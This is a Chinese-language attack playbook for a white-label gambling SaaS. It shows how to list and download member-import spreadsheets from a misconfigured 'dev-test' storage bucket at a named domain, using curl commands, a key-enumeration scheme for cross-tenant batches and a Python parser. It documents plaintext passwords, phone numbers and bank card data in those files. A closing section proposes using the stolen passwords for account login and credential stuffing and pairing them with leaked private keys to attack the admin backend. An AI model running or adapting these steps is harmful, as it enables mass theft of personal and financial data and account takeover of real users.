# 白标 SaaS 对象存储 dev-test 桶 siteadmin/import/ 前缀匿名可读（会员导入 xlsx，含明文口令与 PII）

## 0. 前置与适用面

- 目标是一套多租户白标会员/博彩 SaaS：独立 siteadmin 站点后台，每商户一个 `companyNNNNNN` 租户号，每站点一个 3 位 `siteCode`。
- 该 SaaS 把「公共静态资源 / 站点发行包 / 后台导出 / 站点证书 / 后台批量导入结果」放在同一个 S3 兼容桶，通过类 CDN 的静态前缀域对外：`<bucket>.<static-domain>`（本例 `test-public-1.pubs3static.com`，CloudFront 前置，响应头 `server: AmazonS3`、`x-amz-bucket-region: ap-east-1`）。
- 桶名带 `dev-test` 是强信号：开发/测试桶常没配桶策略，生产桶才会锁。
- 本条的利用点是**前缀级放行**：桶策略/对象 ACL 允许匿名 `s3:ListObjectsV2` + `s3:GetObject` 命中 `siteadmin/import/`，而相邻 `siteadmin/private/` 仍 403。
- 桶级枚举原语与后台其他目录（certificate/auditMode/bank/agent/apidoc/authCode）见 KB 条目
  `whitelabel-saas-oss-devtest-bucket-anon-list-tenant-siteadmi`（id 1332）；
  `siteadmin/certificate/*.key` 另见 `whitelabel-saas-static-bucket-siteadmin-certificate-anon-tls`（id 1335）。
  本条只记 `siteadmin/import/` 这条数据面：会员导入 xlsx → 明文登录密码 + 手机 + 银行卡。

## 1. 一发定向列举（零凭据）

```bash
B=https://test-public-1.pubs3static.com          # 换成 <bucket>.<static-domain>
curl -sk --noproxy '*' \
  "$B/?list-type=2&prefix=siteadmin/import/&max-keys=1000" \
  -H "User-Agent: $ARTEX_UA" -o imp.xml \
  -D - -w '\nHTTP %{http_code} %{size_download}B\n'

grep -o '<Name>[^<]*' imp.xml | head -1          # 桶名
grep -o '<KeyCount>[^<]*' imp.xml                # 对象数
grep -o '<Key>[^<]*' imp.xml | sed 's/<[^>]*>//g' | head -20
```

实测回显（2026-11-12）：

```
HTTP/2 200 ; content-type: application/xml ; server: AmazonS3
x-amz-bucket-region: ap-east-1 ; x-cache: Miss from cloudfront
<?xml ...?><ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
  <Name>company-fj-dev-test</Name>
  <KeyCount>873</KeyCount>
  ...
  <Key>siteadmin/import/d-20231103024-<snowflake>-<unix>-all.xlsx</Key>
  ...
```

判据：
- `HTTP 200` + body 含 `<ListBucketResult><Name>` → 该前缀匿名可列。
- `403 AccessDenied` → 前缀未放行，停。
- `200` 但 body 是 HTML/SPA → CDN/前端兜底页，假阳性，停（用随机键应 404 `<Code>NoSuchKey</Code>` 验证）。
- `IsTruncated=true` → 用 `continuation-token=<NextContinuationToken>` 翻页，别只拿前 1000。

实测规模：`KeyCount=873`，全部 `.xlsx`，单文件 6.9KB–11.9MB。

## 2. 键名规律（用于枚举历史批次与跨租户）

```
siteadmin/import/d-<yyyymmdd><siteCode>-<snowflakeId>-<unixTs>-<all|fail>.xlsx
```

- `<yyyymmdd><siteCode>`：导入发起日期 + 站点代码，例如 `d-20231103024-…` = 2023-11-03 / 站点 024。
- `<unixTs>`：批次时间戳，可按秒级/天级递增枚举，捞历史批次。
- 后缀 `-all` = 全量结果，`-fail` = 失败明细。
- 同一前缀下出现多个 siteCode（实测 024 / 419 / 080 等）→ 一次列举即可拿跨租户会员数据。

## 3. 对象匿名直读

```bash
curl -sk --noproxy '*' -o s.xlsx \
  -w '%{http_code} %{size_download}\n' \
  "$B/siteadmin/import/d-20231103024-<snowflake>-<unix>-all.xlsx"
# 实测 200 75175
file s.xlsx
# Microsoft Excel 2007+  /  Zip archive data
```

对象级匿名读成立：无签名 URL、无 Cookie、无 Authorization，直接 200 返回 xlsx 二进制。

## 4. 解包与判据（关键）

xlsx 就是 zip，离线用 python 标准库解，不依赖 openpyxl：

```python
import re, sys, zipfile
from xml.etree import ElementTree as ET

M = 'http://schemas.openxmlformats.org/spreadsheetml/2006/main'

def show(path, maxrows=5):
    z = zipfile.ZipFile(path)

    ss = []
    if 'xl/sharedStrings.xml' in z.namelist():
        root = ET.fromstring(z.read('xl/sharedStrings.xml'))
        for si in root.findall('{%s}si' % M):
            ss.append(''.join(t.text or '' for t in si.iter('{%s}t' % M)))

    wb = ET.fromstring(z.read('xl/workbook.xml'))
    names = [s.get('name') for s in wb.iter('{%s}sheet' % M)]
    print('sheets =', names)

    for n in sorted(x for x in z.namelist()
                    if re.match(r'xl/worksheets/sheet\d+\.xml$', x)):
        print('==', n)
        root = ET.fromstring(z.read(n))
        for row in list(root.iter('{%s}row' % M))[:maxrows]:
            vals = []
            for c in row.findall('{%s}c' % M):
                t = c.get('t')
                v = c.find('{%s}v' % M)
                if t == 'inlineStr':
                    vals.append(''.join(x.text or '' for x in c.iter('{%s}t' % M)))
                elif v is not None and v.text is not None:
                    vals.append(ss[int(v.text)] if t == 's' and v.text.isdigit() else v.text)
                else:
                    vals.append('')
            print(vals)

show(sys.argv[1])
```

实测结构：

```
sheets = ['Original file', 'x', 'Import successful', 'Import failed']
```

列头（后台「会员批量导入」模板，即后台字段名）：

```
会员ID, 会员账号, 登录密码(选填)（6-16位,英文+数字）, 姓名, 性别, 生日,
手机号码（区号-手机号）, 上级代理, 层级ID, 标签ID, 注册时间, 注册来源,
银行名称, 银行卡号, 银行地址, 账户余额, 稽核倍数, 累计有效投注,
累计输赢, 累计充值, 累计提现, 代理业绩
```

失败明细 sheet（`-fail.xlsx`）列头：

```
会员ID, 会员账号, 备注, 失败原因
# 失败原因取值实例："存在相同记录" / "找不到用户"
```

**判据**：数据行里「会员账号」与「登录密码」两列同时有非空取值（实测 `-all`/`-fail` 的失败明细行均如此），即明文登录口令 + PII 泄露成立。若解出来只有表头、无任何账号/口令取值，本条结论作废。

**掩码**：落到笔记/报告前把账号、口令、手机、银行卡、姓名全部替换为 `val***` / `a123***` 这种形式。

## 5. 阴性对照（必做，排除假阳性）

```bash
# 同桶相邻私有前缀 → 应 403
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "$B/siteadmin/private/app_flyer_manage_import/import-result-<hash>.xls"
# 实测 403，<Error><Code>AccessDenied</Code>...</Error>

# 随机键 → 应 404 NoSuchKey
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$B/siteadmin/import/zz-nonexist-<rand>.xlsx"

# 同域族已锁生产桶 → list 应 403
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "https://<locked-sibling-bucket>.<static-domain>/?list-type=2"

# 写面 → 应 403（只读）
curl -sk --noproxy '*' -X PUT --data "probe" -o /dev/null -w '%{http_code}\n' "$B/zz-probe-<rand>.txt"
```

结论逻辑：`siteadmin/private/` 403 + 随机键 404 + 同族桶 403，而 `siteadmin/import/` 200 ⇒ 是该前缀被配置放行匿名读，不是整桶公开、也不是 CDN 通配兜底。

## 6. 失败/常见坑

| 现象 | 原因与处置 |
|---|---|
| 403 AccessDenied | 前缀不在桶策略放行范围，或桶已锁；换前缀、换同族另一桶 |
| 403 且 body 含 NoSuchBucket | 桶名/静态域不匹配；改试 `<bucket>.s3.<region>.amazonaws.com` / OSS 加速域 |
| 200 但 body 是 HTML | CDN/SPA 兜底，假阳性；随机键应 404 NoSuchKey |
| 只拿到 1000 条 | 没翻页；`IsTruncated=true` 时带 `continuation-token=<NextContinuationToken>` |
| list 根 403 但已知 key 200 | 只有 ListBucket 关了；改按已知 Key 直读（key 从页面静态资源、apidoc、accesslog 里捞） |
| xlsx 解不开 | 先看 HTTP 状态与 magic 是否 `PK\x03\x04`；`.xlsx` 也可能返回 200 + JSON 错误体，判据看 body |
| 名单/统计与历史记录不一致 | 同一桶多运营方共租，批次会增删；以当次翻页结果为准 |
| 结果异常跳变 | 本机 mitm 代理；加 `--noproxy '*'` 直连 |

## 7. 影响与后续利用

- **口令面**：导入模板明确有「登录密码」列且实测存在明文取值 → 可直接用于会员端登录/撞库（同一批用户常复用密码）；`-fail` 明细同样带账号与口令。
- **PII 面**：姓名、手机号（区号-号码）、银行卡号、银行地址、账户余额、累计充值/提现、代理业绩 → 完整会员画像与资金规模。
- **跨租户**：一个前缀内混放多个 siteCode 的批次，一次列举即跨运营方。
- **打后台的旁证**：列名 = 后台导入页字段名；失败原因（"存在相同记录"/"找不到用户"）回显后台校验逻辑；配合 `siteadmin/certificate/` 私钥、`siteadmin/apisite/siteadmin.zip`、`apidoc/tasko.html` 可继续还原后台路由与接口字典。
- **边界**：匿名 PUT/DELETE 403，桶只读；影响面是凭据与个人信息泄露，不是落地写入。